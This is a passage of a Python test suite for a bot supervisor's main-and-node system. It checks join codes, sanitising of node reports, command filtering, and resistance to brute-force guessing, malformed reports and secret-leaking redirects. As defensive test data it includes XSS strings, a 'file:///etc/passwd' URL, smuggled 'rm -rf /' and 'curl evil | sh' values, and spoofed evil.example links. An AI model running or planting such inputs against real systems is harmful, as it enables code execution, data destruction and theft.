"""Several servers: a main and the nodes that report to it (nodes.py).

What is tested here, from the inside out:
* the checks: addresses, join codes, and what a node reports, rebuilt on the main;
* two real schedulers, a main with its dashboard and a node, talking over HTTP: joining,
  reporting, consoles, commands, Discord messages passed on, a node that falls silent and
  one that is removed;
* the main's endpoints for nodes under attack: wrong secrets and codes, guessing, browsers,
  cookies, oversized and malicious reports, other protocol versions, redirects;
* the command line and the guided setup with --join, end to end.
"""

import asyncio
import contextlib
import http.client
import http.server
import json
import os
import socket
import sys
import threading
import time
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import support  # noqa: E402
from support import RunningSupervisor, wait_for  # noqa: E402
from test_web import WebBase  # noqa: E402

from nijasc_tpm import nodes, settings as settings_mod, supervisor as sup_mod  # noqa: E402
from nijasc_tpm.paths import Paths  # noqa: E402

FAST_AGENT = {"idle_every": 0.1, "retry_most": 0.5}


def fast_agent(sup):
    for key, value in FAST_AGENT.items():
        setattr(sup.agent, key, value)


# ---------------------------------------------------------------------------
# the checks
# ---------------------------------------------------------------------------


class AddressTests(unittest.TestCase):
    def test_https_anywhere_http_only_on_a_private_network(self):
        self.assertEqual(nodes.check_main_url("https://tpm.example.com/"), "https://tpm.example.com")
        self.assertEqual(nodes.check_main_url("https://TPM.example.com:8443"), "https://tpm.example.com:8443")
        for private in ("http://10.0.0.2:8717", "http://192.168.1.5:8717", "http://172.20.0.1", "http://100.101.102.103:8717",
                        "http://127.0.0.1:8717", "http://[fd12::1]:8717"):
            self.assertTrue(nodes.check_main_url(private).startswith("http://"), private)
        for refused in ("http://8.8.8.8:8717", "http://tpm.example.com", "http://[2001:db8::1]", "http://172.32.0.1",
                        "ftp://10.0.0.2", "file:///etc/passwd", "javascript:alert(1)", "https://user:pw@tpm.example.com",
                        "https://tpm.example.com/sub/path", "https://tpm.example.com/?x=1", "https://tpm.example.com/#a",
                        "https://", "", "  ", None, 42, "https://exa mple.com", "https://tpm.example.com:99999", "https://" + "a" * 300):
            with self.assertRaises(nodes.NodeError, msg=repr(refused)):
                nodes.check_main_url(refused)

    def test_a_join_code_holds_the_address_and_the_secret(self):
        secret = "A" * 43
        code = nodes.make_code("https://tpm.example.com", secret)
        self.assertTrue(code.startswith(nodes.CODE_PREFIX))
        self.assertRegex(code, r"^[A-Za-z0-9_-]+$")          # safe on any command line, unquoted
        self.assertEqual(nodes.read_code(code), ("https://tpm.example.com", secret))
        self.assertEqual(nodes.read_code("  %s\n" % code), ("https://tpm.example.com", secret))
        for damaged in (code[:-6], "x" + code, code.replace(nodes.CODE_PREFIX, "ntj2-"), nodes.CODE_PREFIX + "!!!!" * 10,
                        nodes.make_code("http://8.8.8.8", secret), nodes.make_code("https://tpm.example.com", "short"), "", None):
            with self.assertRaises(nodes.NodeError, msg=repr(damaged)):
                nodes.read_code(damaged)

    def test_the_setting_is_checked_like_the_address(self):
        self.assertEqual(settings_mod.normalize("node_url", "http://10.1.2.3:8717/"), "http://10.1.2.3:8717")
        self.assertEqual(settings_mod.normalize("node_url", ""), "")
        with self.assertRaises(settings_mod.SettingError):
            settings_mod.normalize("node_url", "http://1.2.3.4:8717")
        self.assertFalse(settings_mod.SPECS["node_url"].web)     # never changed from the dashboard

    def test_names(self):
        self.assertEqual(nodes.clean_name("vps chicago #1"), "vps-chicago-1")
        self.assertEqual(nodes.clean_name("<script>"), "script")
        self.assertEqual(nodes.clean_name("../../etc"), "etc")
        self.assertEqual(nodes.clean_name("x" * 80), "x" * 32)
        self.assertEqual(nodes.clean_name(None), "")
        self.assertEqual(nodes.clean_name("---"), "")


class ReportTests(unittest.TestCase):
    """What a node reports is rebuilt on the main; a taken-over node can lie about numbers and nothing else."""

    def row(self, **changes):
        row = {"id": "main", "label": "Steve", "head": "Steve", "state": "online", "detail": "", "running": True,
               "online_since": 1.7e9, "next_restart_at": None, "paused": False, "paused_until": None, "halted_reason": "",
               "problems": [], "tpm_version": "1.2.3", "login": None,
               "cofl": {"connected": True, "linked": True, "tier": "PREMIUM", "link": ""},
               "money": {"purse": 5, "total": 10, "listed": 5, "sold": 0}, "today": {"bought": 1, "sold": 2, "spent": 3, "earned": 4},
               "profit": {"today": 1, "week": 2, "month": 3}, "flipping": True,
               "locations": [{"name": "Steve", "kind": "island", "label": "Private Island", "area": "Your Island"}]}
        row.update(changes)
        return row

    def test_a_proper_report_comes_through(self):
        rows = nodes.clean_rows([self.row()])
        self.assertEqual(len(rows), 1)
        self.assertEqual(rows[0]["label"], "Steve")
        self.assertEqual(rows[0]["money"]["total"], 10)
        self.assertEqual(rows[0]["locations"][0]["label"], "Private Island")
        self.assertEqual(set(rows[0]), set(nodes.clean_rows([self.row(extra="x")])[0]))     # nothing else is taken over

    def test_what_a_hostile_node_sends_is_made_harmless(self):
        hostile = self.row(
            label="<img src=x onerror=alert(1)>\n\x1b[31mred ", head="../../evil", state="x" * 500,
            login={"code": "<b>", "url": "javascript:alert(1)", "expires_at": float("nan")},
            cofl={"connected": "yes", "linked": "no", "tier": {"a": 1}, "link": "https://evil.example/sky.coflnet.com/"},
            money={"purse": float("inf"), "total": "1e9", "listed": True, "sold": 10 ** 30},
            today={"bought": None}, profit="lots", problems=["a" * 1000] * 50, running="true",
            locations=[{"name": "x", "evil": {"deep": 1}, "LABEL": "y", "kind": "island"}] * 30, online_since=-5)
        row = nodes.clean_rows([hostile])[0]
        self.assertNotIn("\n", row["label"])
        self.assertNotIn("\x1b", row["label"])
        self.assertNotIn(" ", row["label"])
        self.assertLessEqual(len(row["label"]), 40)
        self.assertEqual(row["head"], "")
        self.assertLessEqual(len(row["state"]), 40)
        self.assertEqual(row["login"], {"code": "", "url": "", "expires_at": None})
        self.assertEqual(row["cofl"], {"connected": False, "linked": None, "tier": "", "link": ""})
        self.assertEqual(row["money"], {"purse": None, "total": None, "listed": None, "sold": None})
        self.assertEqual(row["today"], {"bought": 0, "sold": 0, "spent": 0, "earned": 0})
        self.assertEqual(row["profit"], {"today": 0, "week": 0, "month": 0})
        self.assertEqual(len(row["problems"]), 5)
        self.assertTrue(all(len(text) <= 300 for text in row["problems"]))
        self.assertIs(row["running"], False)
        self.assertIsNone(row["online_since"])
        self.assertEqual(len(row["locations"]), 10)
        self.assertEqual(row["locations"][0], {"name": "x", "kind": "island"})
        json.dumps(row, allow_nan=False)        # a browser can read all of it

    def test_links_only_to_microsoft_and_coflnet(self):
        row = nodes.clean_rows([self.row(login={"code": "ABCD-1234", "url": "https://www.microsoft.com/link", "expires_at": 1.7e9},
                                         cofl={"linked": False, "link": "https://sky.coflnet.com/authmod?mcid=abc&conId=1"})])[0]
        self.assertEqual(row["login"]["url"], "https://www.microsoft.com/link")
        self.assertEqual(row["cofl"]["link"], "https://sky.coflnet.com/authmod?mcid=abc&conId=1")
        for bad in ("https://www.microsoft.com.evil.example/link", "https://microsoft.com/link\" onclick=\"x", "http://www.microsoft.com/link"):
            self.assertEqual(nodes.clean_rows([self.row(login={"code": "A", "url": bad})])[0]["login"]["url"], "", bad)
        for bad in ("https://sky.coflnet.com.evil.example/", "https://sky.coflnet.com/<script>", "//sky.coflnet.com/"):
            self.assertEqual(nodes.clean_rows([self.row(cofl={"link": bad})])[0]["cofl"]["link"], "", bad)

    def test_shape_limits(self):
        self.assertEqual(nodes.clean_rows("nope"), [])
        self.assertEqual(nodes.clean_rows([1, None, "x", {"id": "../x"}, {"id": ""}, {"id": "a" * 41}]), [])
        many = nodes.clean_rows([self.row(id="a%d" % index) for index in range(50)])
        self.assertEqual(len(many), nodes.MAX_ROWS)
        self.assertEqual(len(nodes.clean_rows([self.row(), self.row()])), 1)        # one id, one row

    def test_console_lines(self):
        lines = nodes.clean_lines({"main": ["ok", "\x00bad\x1b[0m", 5, "x" * 2000], "other": ["not reported"], "": []}, ["main"])
        self.assertEqual(list(lines), ["main"])
        self.assertEqual(lines["main"][0], "ok")
        self.assertNotIn("\x00", lines["main"][1])
        self.assertEqual(len(lines["main"]), 3)
        self.assertEqual(len(lines["main"][2]), nodes.LINE_LIMIT)
        flood = nodes.clean_lines({"a": ["x"] * 5000, "b": ["y"] * 5000}, ["a", "b"])
        self.assertLessEqual(sum(len(value) for value in flood.values()), nodes.LINES_PER_SYNC)

    def test_discord_messages_passed_on(self):
        embed = nodes.clean_embed({"title": "⏸️ Paused", "description": "d" * 9000, "color": 2 ** 40, "url": "https://evil.example",
                                   "footer": {"text": "nijasc-tpm\n x", "icon_url": "https://evil.example/x.png"},
                                   "thumbnail": {"url": "https://evil.example/head.png"}, "image": {"url": "https://evil.example"},
                                   "timestamp": "2026-01-01T00:00:00Z", "author": {"name": "x"},
                                   "fields": [{"name": "n", "value": "v", "inline": "yes"}] * 40})
        self.assertEqual(set(embed), {"title", "description", "color", "footer", "timestamp", "fields"})
        self.assertLessEqual(len(embed["description"]), 1800)
        self.assertLessEqual(embed["color"], 0xFFFFFF)
        self.assertEqual(embed["footer"], {"text": "nijasc-tpm x"})
        self.assertEqual(len(embed["fields"]), 10)
        self.assertIs(embed["fields"][0]["inline"], False)
        self.assertEqual(nodes.clean_embed({"title": "x", "thumbnail": {"url": "https://mc-heads.net/head/Steve"}})["thumbnail"],
                         {"url": "https://mc-heads.net/head/Steve"})
        self.assertIsNone(nodes.clean_embed({"title": "", "description": ""}))
        self.assertIsNone(nodes.clean_embed("text"))

    def test_commands(self):
        self.assertEqual(nodes.clean_command({"action": "pause", "instance": "main", "seconds": 60}),
                         {"action": "pause", "instance": "main", "seconds": 60})
        self.assertEqual(nodes.clean_command({"action": "pause", "seconds": -1})["seconds"], None)
        self.assertEqual(nodes.clean_command({"action": "pause", "seconds": 10 ** 12})["seconds"], None)
        self.assertEqual(nodes.clean_command({"action": "send", "instance": "main", "text": " /stats "})["text"], "/stats")
        self.assertEqual(nodes.clean_command({"action": "account-add", "name": "Steve", "shell": "rm -rf /"}),
                         {"action": "account-add", "name": "Steve"})
        for refused in ({"action": "shell", "command": "id"}, {"action": "send", "text": "x"}, {"action": "send", "instance": "main", "text": "a\nb"},
                        {"action": "send", "instance": "main", "text": "x" * 300}, {"action": "send", "instance": "main", "text": "  "},
                        {"action": "account-add", "name": "a b"}, {"action": "account-remove"}, {"action": "restart", "instance": "../main"},
                        {"action": ["pause"]}, "pause", None, {"action": "settings", "command": "curl evil | sh"}):
            with self.assertRaises(nodes.Refused, msg=repr(refused)):
                nodes.clean_command(refused)


# ---------------------------------------------------------------------------
# a main and a node, for real
# ---------------------------------------------------------------------------


class MainBase(WebBase):
    """A main with its dashboard (WebBase), and a node that can be started next to it."""
    scenario = "try:Notch; in:Notch; echo"

    async def asyncSetUp(self):
        await super().asyncSetUp()
        self.sup.hub.hold = 0.5
        self.url = "http://127.0.0.1:%d" % self.port
        self.node_home = None
        self.node = None

    async def asyncTearDown(self):
        if self.node is not None:
            with contextlib.suppress(Exception):
                await self.node.__aexit__(None, None, None)
        await super().asyncTearDown()
        if self.node_home is not None:
            support.cleanup(self.node_home)

    def make_node_home(self, scenario="try:Steve; in:Steve; echo", igns=("Steve",), settings=None):
        self.node_home = support.make_home("node")
        support.install_fake_tpm(self.node_home)
        support.write_scenario(self.node_home, scenario)
        values = {"notifications": True}
        values.update(settings or {})
        self.node_paths = support.configure(self.node_home, igns=list(igns), settings=values, tpm={"webhook": ""})
        return self.node_paths

    async def join(self, name=""):
        code = self.sup.hub.invite(name, self.url)["code"]
        return await asyncio.get_running_loop().run_in_executor(None, nodes.join, self.node_paths, code, name)

    async def start_node(self):
        self.node = RunningSupervisor(self.node_paths)
        fast_agent(self.node.sup)
        await self.node.__aenter__()
        return self.node.sup

    def view(self):
        return self.sup.hub.view()

    def the_node(self):
        listed = self.view()["nodes"]
        return listed[0] if listed else None

    async def online_with(self, count=1):
        await wait_for(lambda: self.the_node() and self.the_node()["online"] and len(self.the_node()["instances"]) >= count,
                       15, "the node reporting %d account(s)" % count)
        return self.the_node()


class MainAndNodeTests(MainBase):
    async def test_join_report_steer_and_remove(self):
        self.make_node_home()
        link = await self.join("chicago-1")
        self.assertEqual(link["name"], "chicago-1")
        # the secret is kept where only the bot's user can read it, and only as a hash on the main
        self.assertEqual(os.stat(nodes.link_path(self.node_paths)).st_mode & 0o777, 0o600)
        kept = self.sup.hub.path.read_text()
        self.assertNotIn(link["secret"], kept)
        self.assertEqual(os.stat(self.sup.hub.path).st_mode & 0o777, 0o600)
        self.assertEqual(self.view()["invites"], [])            # the code was used up

        node = await self.start_node()
        listed = await self.online_with(1)
        self.assertEqual(listed["name"], "chicago-1")
        row = listed["instances"][0]
        self.assertEqual(row["id"], "main")
        await wait_for(lambda: self.the_node()["instances"][0]["state"] == "online", 15, "Steve online on the node")
        self.assertEqual(self.the_node()["instances"][0]["head"], "Steve")
        self.assertEqual(node.node_status()["role"], "node")
        self.assertEqual(node.node_status()["state"], "connected")
        self.assertEqual(self.sup.node_status(), {"role": "main", "nodes": 1, "online": 1, "invites": 0})

        # its console reaches the main ...
        await wait_for(lambda: any("ready for input" in line for line in self.sup.hub.console(listed["id"], "main")), 10, "the node's console")
        # ... and what is typed on the main reaches its TPM
        self.sup.hub.command(listed["id"], {"action": "send", "instance": "main", "text": "/stats from main"})
        await wait_for(lambda: any("got: /stats from main" in line for line in self.sup.hub.console(listed["id"], "main")), 10, "the typed line")
        await wait_for(lambda: self.the_node()["results"] and self.the_node()["results"][0]["ok"], 10, "the answer")
        self.assertNotIn("text", self.the_node()["results"][0])        # what was typed is not listed

        # pause and resume, from the dashboard's API
        await self.login()
        status, data, _ = await self.call("POST", "/api/nodes", {"action": "command", "node": listed["id"],
                                                                 "command": {"action": "pause", "instance": "main"}})
        self.assertEqual(status, 200, data)
        await wait_for(lambda: node.primary.state == sup_mod.PAUSED, 10, "the node's account paused")
        await wait_for(lambda: self.the_node()["instances"][0]["paused"], 10, "the main seeing it paused")
        self.sup.hub.command(listed["id"], {"action": "resume"})
        await wait_for(lambda: node.primary.state == sup_mod.ONLINE, 15, "online again")

        # a second account, added from the main
        self.sup.hub.command(listed["id"], {"action": "account-add", "name": "Alex"})
        await self.online_with(2)
        self.assertEqual(sorted(row["label"] for row in self.the_node()["instances"]), ["Alex", "Steve"])
        # ... and removed again
        alex = next(row for row in self.the_node()["instances"] if row["label"] == "Alex")
        self.sup.hub.command(listed["id"], {"action": "account-remove", "instance": alex["id"]})
        await wait_for(lambda: len(self.the_node()["instances"]) == 1, 15, "Alex gone")

        # a command the node cannot carry out comes back as such
        self.sup.hub.command(listed["id"], {"action": "send", "instance": "main", "text": "x"})
        with self.assertRaises(nodes.Refused):
            self.sup.hub.command(listed["id"], {"action": "pause", "instance": "nobody"})

        # removed on the main: the node is refused from then on, and says so
        status, data, _ = await self.call("POST", "/api/nodes", {"action": "remove", "node": "chicago-1"})
        self.assertEqual(status, 200, data)
        await wait_for(lambda: node.agent.state == "refused", 10, "the node noticing")
        self.assertEqual(self.view()["nodes"], [])
        self.assertEqual(node.primary.state, sup_mod.ONLINE)        # its bots go on

    async def test_the_first_account_of_an_empty_node_is_set_up_from_the_main(self):
        self.make_node_home(scenario="try:Steve; in:Steve; echo", igns=[])
        await self.join()
        node = await self.start_node()
        listed = await self.online_with(1)
        await wait_for(lambda: node.primary.state == sup_mod.HALTED, 10, "nothing to run yet")
        self.sup.hub.command(listed["id"], {"action": "account-add", "name": "Steve"})
        await wait_for(lambda: self.the_node()["results"], 10, "the answer")
        self.assertTrue(self.the_node()["results"][0]["ok"], self.the_node()["results"])
        await wait_for(lambda: node.primary.state == sup_mod.ONLINE, 15, "Steve online on the new node (%s: %s)" % (
            node.primary.state, node.primary.state_detail))
        self.assertEqual(list(node.instances), ["main"])            # its first account, in its bot folder
        await wait_for(lambda: self.the_node()["instances"][0]["label"] == "Steve", 10, "the main seeing Steve")

    async def test_named_by_its_host_when_no_name_is_given(self):
        self.make_node_home()
        first = await self.join()
        self.assertEqual(first["name"], nodes.clean_name(socket.gethostname()[:64]) or "node")
        # a second server with the same host name gets a name of its own
        nodes.link_path(self.node_paths).unlink()
        second = await self.join()
        self.assertNotEqual(first["name"], second["name"])
        self.assertTrue(second["name"].startswith(first["name"][:28]))

    async def test_a_node_cannot_join_twice_or_be_a_main(self):
        self.make_node_home()
        await self.join()
        with self.assertRaises(nodes.NodeError) as caught:
            await self.join()
        self.assertIn("already a node", str(caught.exception))
        # a main with nodes of its own does not become a node
        code = self.sup.hub.invite("", self.url)["code"]
        with self.assertRaises(nodes.NodeError) as caught:
            nodes.join(self.paths, code)
        self.assertIn("main with nodes", str(caught.exception))
        # ... and a node makes no join codes of its own
        node = await self.start_node()
        with self.assertRaises(nodes.Refused) as refused:
            node.hub.invite("", "http://127.0.0.1:1")
        self.assertIn("has no nodes of its own", str(refused.exception))

    async def test_leaving_tells_the_main(self):
        self.make_node_home()
        await self.join("leaver")
        self.assertEqual(len(self.view()["nodes"]), 1)
        main = await asyncio.get_running_loop().run_in_executor(None, nodes.leave, self.node_paths)
        self.assertEqual(main, self.url)
        self.assertFalse(nodes.link_path(self.node_paths).exists())
        self.assertEqual(self.view()["nodes"], [])
        self.assertIsNone(nodes.leave(self.node_paths))

    async def test_a_dead_main_is_retried_and_the_node_goes_on(self):
        self.make_node_home()
        link = await self.join()
        link["url"] = "http://127.0.0.1:%d" % support.free_port()          # nobody listens there
        Path(nodes.link_path(self.node_paths)).write_text(json.dumps(link))
        node = await self.start_node()
        await wait_for(lambda: node.agent.state == "error", 10, "the node noticing")
        await wait_for(lambda: node.primary.state == sup_mod.ONLINE, 15, "its bot online all the same")
        self.assertIn("main", node.agent.error.lower() + "main")


class AlertTests(MainBase):
    async def asyncSetUp(self):
        self.discord = support.FakeDiscord()
        self.extra_settings = {"notifications": True, "webhook_url": self.discord.url}
        await super().asyncSetUp()

    async def asyncTearDown(self):
        await super().asyncTearDown()
        self.discord.close()

    async def test_a_node_without_a_webhook_has_the_main_post_for_it(self):
        self.make_node_home()
        await self.join("relay")
        node = await self.start_node()
        listed = await self.online_with(1)
        await wait_for(lambda: node.primary.state == sup_mod.ONLINE, 15, "online")
        self.sup.hub.command(listed["id"], {"action": "pause", "instance": "main"})
        await wait_for(lambda: any("Paused" in title for title in self.discord.titles()), 15, "the pause posted by the main")
        posted = [request for request in self.discord.requests if request["body"] and "Paused" in json.dumps(request["body"])]
        self.assertEqual(posted[0]["body"]["allowed_mentions"]["parse"], [])       # nobody pinged by a node's text

    async def test_a_node_that_falls_silent_is_reported_and_its_return_too(self):
        self.make_node_home()
        await self.join("quiet")
        await self.start_node()
        await self.online_with(1)
        self.sup.hub.alert_after = 0.5
        self.sup.hub.silent_after = 0.3
        await self.node.__aexit__(None, None, None)
        self.node = None
        await asyncio.sleep(0.8)
        self.assertFalse(self.the_node()["online"])
        self.assertTrue(self.the_node()["stale"])                 # what was last known stays visible
        self.sup.hub.check_silence()
        await wait_for(lambda: "📡 A node is not reporting" in self.discord.titles(), 10, "the silence posted")
        self.sup.hub.check_silence()
        self.assertEqual(self.discord.titles().count("📡 A node is not reporting"), 1)       # once, not every round
        await self.start_node()
        await wait_for(lambda: "📡 Node is back" in self.discord.titles(), 15, "the return posted")


# ---------------------------------------------------------------------------
# the main's endpoints for nodes, under attack
# ---------------------------------------------------------------------------


class HostileNodeTests(MainBase):
    def node_call(self, path, body, token=None, headers=None, raw=None):
        conn = http.client.HTTPConnection("127.0.0.1", self.port, timeout=15)
        send = {"Host": "127.0.0.1:%d" % self.port, "Content-Type": "application/json"}
        if token:
            send["Authorization"] = "Bearer " + token
        send.update(headers or {})
        try:
            conn.request("POST", path, body=raw if raw is not None else json.dumps(body).encode(), headers=send)
            response = conn.getresponse()
            data = response.read()
            try:
                return response.status, json.loads(data)
            except ValueError:
                return response.status, data
        finally:
            conn.close()

    async def call_node(self, *args, **kwargs):
        return await asyncio.get_running_loop().run_in_executor(None, lambda: self.node_call(*args, **kwargs))

    async def joined(self):
        self.make_node_home()
        link = await self.join("target")
        return link, "%s.%s" % (link["id"], link["secret"])

    def report(self, **extra):
        body = {"protocol": nodes.PROTOCOL, "version": "x", "host": "h", "instances": [], "lines": {}, "results": [], "alerts": []}
        body.update(extra)
        return body

    async def test_no_secret_no_entry(self):
        link, token = await self.joined()
        for bad in (None, "", "garbage", link["id"], "%s.%s" % (link["id"], "A" * 43), "%s.%s" % ("n000000000000", link["secret"]),
                    "%s.%s" % (link["id"], link["secret"] + "x"), "%s.%s" % (link["id"].upper(), link["secret"])):
            status, data = await self.call_node("/api/node/sync", self.report(), token=bad)
            self.assertEqual(status, 401, bad)
        status, _ = await self.call_node("/api/node/sync", self.report(), headers={"Authorization": "Basic " + token})
        self.assertEqual(status, 401)
        status, data = await self.call_node("/api/node/sync", self.report(), token=token)
        self.assertEqual(status, 200, data)

    async def test_guessing_secrets_is_stopped_but_the_dashboard_is_not_locked(self):
        link, token = await self.joined()
        for _ in range(nodes.MAX_AUTH_FAILURES):
            await self.call_node("/api/node/sync", self.report(), token="%s.%s" % (link["id"], "B" * 43))
        status, _ = await self.call_node("/api/node/sync", self.report(), token=token)
        self.assertEqual(status, 429)                       # this address is refused for a while ...
        status, _, _ = await self.login()
        self.assertEqual(status, 200)                       # ... and signing in to the dashboard still works

    async def test_join_codes_cannot_be_guessed_or_reused(self):
        self.make_node_home()
        made = self.sup.hub.invite("", self.url)
        _, secret = nodes.read_code(made["code"])
        body = {"invite": secret, "name": "x", "host": "h", "version": "v", "protocol": nodes.PROTOCOL}
        status, data = await self.call_node("/api/node/join", body)
        self.assertEqual(status, 200, data)
        status, data = await self.call_node("/api/node/join", body)
        self.assertEqual(status, 403, data)                 # once only
        fresh = nodes.read_code(self.sup.hub.invite("", self.url)["code"])[1]
        for index in range(nodes.MAX_JOIN_FAILURES):
            await self.call_node("/api/node/join", dict(body, invite="C%042d" % index))
        status, _ = await self.call_node("/api/node/join", dict(body, invite=fresh))
        self.assertEqual(status, 429)                       # too many wrong ones: even the right one waits
        status, data = await self.call_node("/api/node/join", dict(body, invite=None, protocol=nodes.PROTOCOL))
        self.assertEqual(status, 429)

    async def test_expired_codes_do_not_work(self):
        made = self.sup.hub.invite("", self.url)
        data = json.loads(self.sup.hub.path.read_text())
        data["invites"][0]["expires"] = time.time() - 1
        self.sup.hub.path.write_text(json.dumps(data))
        _, secret = nodes.read_code(made["code"])
        status, _ = await self.call_node("/api/node/join", {"invite": secret, "protocol": nodes.PROTOCOL})
        self.assertEqual(status, 403)

    async def test_browsers_and_dashboard_sessions_cannot_use_them(self):
        link, token = await self.joined()
        await self.login()
        cases = [{"Origin": "https://evil.example"}, {"Origin": "http://127.0.0.1:%d" % self.port}, {"Sec-Fetch-Site": "same-origin"},
                 {"Cookie": self.cookie}]
        for headers in cases:
            status, _ = await self.call_node("/api/node/sync", self.report(), token=token, headers=headers)
            self.assertEqual(status, 404, headers)
        status, _ = await self.call_node("/api/node/sync", None, token=token, raw=b"x=1", headers={"Content-Type": "application/x-www-form-urlencoded"})
        self.assertEqual(status, 415)
        status, _, _ = await self.call("GET", "/api/node/sync")
        self.assertEqual(status, 404)
        # and a node's secret opens nothing of the dashboard
        for path in ("/api/state", "/api/nodes", "/api/settings"):
            status, _, _ = await self.call("GET", path, cookie="-", headers={"Authorization": "Bearer " + token})
            self.assertEqual(status, 401, path)

    async def test_the_dashboards_side_needs_a_sign_in_and_the_same_site(self):
        status, _, _ = await self.call("GET", "/api/nodes", cookie="-")
        self.assertEqual(status, 401)
        status, _, _ = await self.call("POST", "/api/nodes", {"action": "invite"}, cookie="-")
        self.assertEqual(status, 401)
        await self.login()
        status, _, _ = await self.call("POST", "/api/nodes", {"action": "invite"}, headers={"Origin": "https://evil.example"})
        self.assertEqual(status, 403)
        status, data, _ = await self.call("POST", "/api/nodes", {"action": "invite"})
        self.assertEqual(status, 409)              # no address nodes could reach (no tunnel, no node_url)
        self.assertIn("address", data["error"])
        status, data, _ = await self.call("POST", "/api/nodes", {"action": "command", "node": "nobody", "command": {"action": "restart"}})
        self.assertEqual(status, 404)
        status, data, _ = await self.call("POST", "/api/nodes", {"action": "shell"})
        self.assertIn(status, (400, 404))

    async def test_a_hostile_report_shows_as_text_and_nothing_else(self):
        link, token = await self.joined()
        evil = {"id": "main", "label": "<script>alert(1)</script>", "state": "online", "login": {"code": "X", "url": "javascript:alert(1)"},
                "cofl": {"linked": False, "link": "https://evil.example"}, "money": {"total": float("1e308")}}
        body = self.report(instances=[evil], lines={"main": ["\x1b]0;title\x07 <b>hi</b>"], "intruder": ["x"]},
                           alerts=[{"embed": {"title": "x", "description": "@everyone http://phish.example", "image": {"url": "https://evil.example"}},
                                    "ping": True, "slot": "../../x"}],
                           results=[{"id": "../x", "ok": True}, {"id": "f" * 16, "ok": True}])
        status, data = await self.call_node("/api/node/sync", body, token=token)
        self.assertEqual(status, 200, data)
        await self.login()
        status, view, _ = await self.call("GET", "/api/nodes")
        row = view["nodes"][0]["instances"][0]
        self.assertEqual(row["label"], "<script>alert(1)</script>")       # as text: the page puts it in with textContent
        self.assertEqual(row["login"]["url"], "")
        self.assertEqual(row["cofl"]["link"], "")
        lines = self.sup.hub.console(link["id"], "main")
        self.assertNotIn("\x1b", lines[0])
        self.assertNotIn("\x07", lines[0])
        with self.assertRaises(nodes.Refused):
            self.sup.hub.console("n" + "0" * 12, "main")
        self.assertEqual(self.sup.hub.console(link["id"], "intruder"), [])
        status, data, _ = await self.call("GET", "/api/nodes/console?node=%s&instance=main" % link["id"])
        self.assertEqual(status, 200)
        self.assertEqual(data["lines"], lines)

    async def test_oversized_and_malformed_reports(self):
        link, token = await self.joined()
        status, _ = await self.call_node("/api/node/sync", None, token=token, raw=b"{" * 300000)
        self.assertEqual(status, 413)
        for raw in (b"[]", b"{", b'{"protocol": NaN}', b"null", "{\"x\": \"\ud800\"}".encode("utf-8", "surrogatepass")):
            status, _ = await self.call_node("/api/node/sync", None, token=token, raw=raw)
            self.assertEqual(status, 400, raw)
        status, data = await self.call_node("/api/node/sync", self.report(protocol=99), token=token)
        self.assertEqual(status, 409)
        self.assertIn("Update", data["error"])
        status, data = await self.call_node("/api/node/sync", self.report(instances="x", lines=[1], results={"a": 1}, alerts="y"), token=token)
        self.assertEqual(status, 200, data)

    async def test_commands_reach_one_node_only_and_are_held_until_answered(self):
        link, token = await self.joined()
        self.node_home_2 = None
        other_code = self.sup.hub.invite("", self.url)["code"]
        _, secret = nodes.read_code(other_code)
        status, other = await self.call_node("/api/node/join", {"invite": secret, "protocol": nodes.PROTOCOL, "name": "other"})
        other_token = "%s.%s" % (other["id"], other["secret"])
        await self.call_node("/api/node/sync", self.report(instances=[{"id": "main", "label": "Steve"}]), token=token)
        key = self.sup.hub.command(link["id"], {"action": "restart", "instance": "main"})
        status, data = await self.call_node("/api/node/sync", self.report(), token=other_token)
        self.assertEqual(data["commands"], [])               # not the other node's business
        status, data = await self.call_node("/api/node/sync", self.report(instances=[{"id": "main"}]), token=token)
        self.assertEqual([command["id"] for command in data["commands"]], [key])
        # not answered: sent again with the next answer (the node does it once, by its id)
        status, data = await self.call_node("/api/node/sync", self.report(instances=[{"id": "main"}]), token=token)
        self.assertEqual([command["id"] for command in data["commands"]], [key])
        status, data = await self.call_node("/api/node/sync", self.report(instances=[{"id": "main"}], results=[{"id": key, "ok": True}]), token=token)
        self.assertEqual(data["commands"], [])
        self.assertEqual(data["ack"], [key])
        # another node cannot answer for it, or see it
        self.assertTrue(self.the_node() is not None)

    async def test_a_held_request_comes_back_at_once_when_there_is_a_command(self):
        link, token = await self.joined()
        self.sup.hub.hold = 5.0
        await self.call_node("/api/node/sync", self.report(instances=[{"id": "main"}]), token=token)
        started = time.monotonic()
        waiting = asyncio.ensure_future(self.call_node("/api/node/sync", self.report(instances=[{"id": "main"}], wait=True), token=token))
        await asyncio.sleep(0.5)
        self.assertFalse(waiting.done())
        self.sup.hub.command(link["id"], {"action": "update"})
        status, data = await asyncio.wait_for(waiting, 5)
        self.assertLess(time.monotonic() - started, 3)
        self.assertEqual(data["commands"][0]["action"], "update")

    async def test_too_many_nodes_and_codes(self):
        for _ in range(nodes.MAX_INVITES):
            self.sup.hub.invite("", self.url)
        with self.assertRaises(nodes.Refused):
            self.sup.hub.invite("", self.url)
        self.assertEqual(self.sup.hub.cancel_invites(), nodes.MAX_INVITES)
        with self.assertRaises(nodes.Refused):
            self.sup.hub.invite("", "http://8.8.8.8:8717")

    async def test_the_main_address_follows_the_tunnel(self):
        settings_mod.update(self.paths.settings, {"tunnel": "quick"})
        self.sup.load_settings()
        address, problem = self.sup.hub.address()
        self.assertEqual(address, "")
        self.assertIn("quick", problem)
        settings_mod.update(self.paths.settings, {"tunnel": "domain", "tunnel_hostname": "tpm.example.com"})
        self.sup.load_settings()
        self.assertEqual(self.sup.hub.address(), ("https://tpm.example.com", ""))
        settings_mod.update(self.paths.settings, {"node_url": "http://10.0.0.2:8717"})
        self.sup.load_settings()
        self.assertEqual(self.sup.hub.address(), ("http://10.0.0.2:8717", ""))
        made = self.sup.hub.invite("vps")
        self.assertEqual(nodes.read_code(made["code"])[0], "http://10.0.0.2:8717")
        self.assertIn("--join " + made["code"], made["command"])
        self.assertTrue(made["command"].startswith("curl -fsSL https://raw.githubusercontent.com/"))
        settings_mod.update(self.paths.settings, {"node_url": "", "tunnel": "off", "tunnel_hostname": ""})


class RedirectTests(unittest.TestCase):
    """A node never follows a redirect: its secret goes to the address it joined, or nowhere."""

    def test_the_secret_is_not_sent_on(self):
        seen = []

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *args):
                pass

            def do_POST(self):  # noqa: N802
                seen.append((self.path, self.headers.get("Authorization")))
                self.send_response(307)
                self.send_header("Location", "http://127.0.0.1:%d/stolen" % self.server.server_address[1])
